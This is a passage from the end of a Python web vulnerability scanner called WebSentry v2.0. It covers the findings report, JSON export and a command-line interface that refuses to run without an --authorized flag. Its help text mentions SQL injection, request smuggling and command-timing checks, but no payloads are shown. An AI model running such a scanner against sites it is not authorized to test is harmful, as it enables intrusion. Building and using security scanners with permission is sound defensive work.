    print(f" Time        : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    print(f" Requests    : {self.requests_made}")
    print(f" Modules run : {len(modules_run)}/{len(MODULES)}")
    counts = {}
    for f in self.findings:
        counts[f.severity] = counts.get(f.severity, 0) + 1
    print(" Summary     : " + "  ".join(
        f"{k.upper()}={v}" for k, v in
        sorted(counts.items(), key=lambda x: order.get(x[0], 5))))
    if self.errors:
        print(f" Module errs : {len(self.errors)}")
    print("=" * 62)

    for i, f in enumerate(self.findings, 1):
        print(f"\n {i}. [{f.severity.upper()}] {f.title}")
        print(f"    module : {f.module}" + (f"  |  OWASP {f.owasp}" if f.owasp else ""))
        print(f"    {f.detail}")
        if f.evidence:
            print(f"    evidence: {f.evidence[:180]}")

    if not self.findings:
        print("\n No issues found (target may be well hardened).")

    stamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    host = re.sub(r"[^a-zA-Z0-9]", "_", self.host) or "target"
    fname = f"vuln_report_{host}_{stamp}.json"
    with open(fname, "w", encoding="utf-8") as fh:
        json.dump({
            "tool": "WebSentry v2.0",
            "target": self.base_url,
            "scanned_at": datetime.now().isoformat(),
            "requests_made": self.requests_made,
            "modules_total": len(MODULES),
            "modules_run": modules_run,
            "module_errors": self.errors,
            "findings_count": len(self.findings),
            "findings": [f.as_dict() for f in self.findings],
        }, fh, indent=2)
    print(f"\n [i] JSON report saved -> {fname}")
    return fname


# =========================================================================
# CLI
# =========================================================================
def main():
    global MAX_PAYLOADS_PER_PARAM
    print(c(BANNER, "1;36"))
    ap = argparse.ArgumentParser(
        description="WebSentry v2.0 - 60-module web pentest/bug-bounty detector "
                    "(AUTHORIZED USE ONLY)")
    ap.add_argument("url", nargs="?", help="Target URL (must be YOURS / authorized)")
    ap.add_argument("--authorized", action="store_true",
                    help="Confirm you are authorized to test this target (required)")
    ap.add_argument("--delay", type=float, default=DELAY, help="Delay between requests")
    ap.add_argument("--timeout", type=int, default=TIMEOUT, help="Per-request timeout")
    ap.add_argument("--fast", action="store_true",
                    help="Skip slow checks (time-based SQLi, smuggling, cmd timing)")
    ap.add_argument("--threads", type=int, default=1, help="Parallel module workers")
    ap.add_argument("--modules", type=str, default="", help="Comma-separated module names/fragments")
    ap.add_argument("--skip", type=str, default="", help="Comma-separated modules to skip")
    ap.add_argument("--max-payloads", type=int, default=MAX_PAYLOADS_PER_PARAM,
                    help="Max payloads per parameter (XSS)")
    ap.add_argument("--list-modules", action="store_true", help="List all modules and exit")
    args = ap.parse_args()

    MAX_PAYLOADS_PER_PARAM = max(1, args.max_payloads)

    if args.list_modules:
        print(f" {len(MODULES)} modules available:\n")
        for name, owasp, level, desc in MODULES:
            print(f"  {name:<24} {owasp}  {level:<8} {desc}")
        return

    if not args.authorized:
        print(c("[!] AUTHORIZATION GATE", "1;91"))
        print("    Scanning systems without permission is ILLEGAL.")
        print("    Re-run with:  --authorized")
        print("    Only scan targets you own or have written permission to test.")
        sys.exit(2)

    if not args.url:
        ap.error("target URL is required (or use --list-modules)")

    url = args.url
    if not url.startswith(("http://", "https://")):
        url = "http://" + url

    detector = VulnDetector(url, args)
    modules_filter = [t for t in args.modules.split(",") if t.strip()] or None
    skip_filter = [t for t in args.skip.split(",") if t.strip()] or None
    detector.run(modules_filter, skip_filter)


# patch class methods onto class object
VulnDetector.run = run
VulnDetector._run_one = _run_one
VulnDetector.report = report

if __name__ == "__main__":
    main()
